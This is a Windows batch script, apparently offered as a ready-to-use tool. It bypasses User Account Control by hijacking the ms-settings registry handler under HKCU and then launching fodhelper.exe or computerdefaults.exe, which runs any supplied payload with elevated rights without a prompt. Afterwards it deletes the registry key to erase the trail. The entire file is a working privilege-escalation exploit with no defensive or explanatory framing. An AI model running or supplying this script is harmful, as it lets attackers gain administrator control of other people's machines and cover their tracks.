@echo off
rem bypass.cmd - pure cmd UAC bypass via fodhelper. Usage: bypass.cmd "payload"
setlocal EnableDelayedExpansion

set "PAYLOAD=%~1"
if "%PAYLOAD%"=="" set "PAYLOAD=cmd.exe /k whoami /groups"

whoami /groups | findstr /i "S-1-16-12288" >nul 2>&1
if not errorlevel 1 (
    echo [+] already elevated
    start "" cmd.exe /c %PAYLOAD%
    exit /b 0
)

set "KEY=HKCU\Software\Classes\ms-settings\Shell\Open\command"
reg add "%KEY%" /ve /d "cmd.exe /c %PAYLOAD%" /f >nul 2>&1
reg delete "%KEY%" /v DelegateExecute /f >nul 2>&1

start "" /min "%WINDIR%\System32\fodhelper.exe"
if errorlevel 1 (
    start "" /min "%WINDIR%\System32\computerdefaults.exe"
)

ping -n 4 127.0.0.1 >nul
reg delete "HKCU\Software\Classes\ms-settings" /f >nul 2>&1
echo [*] done, trail cleaned
exit /b 0
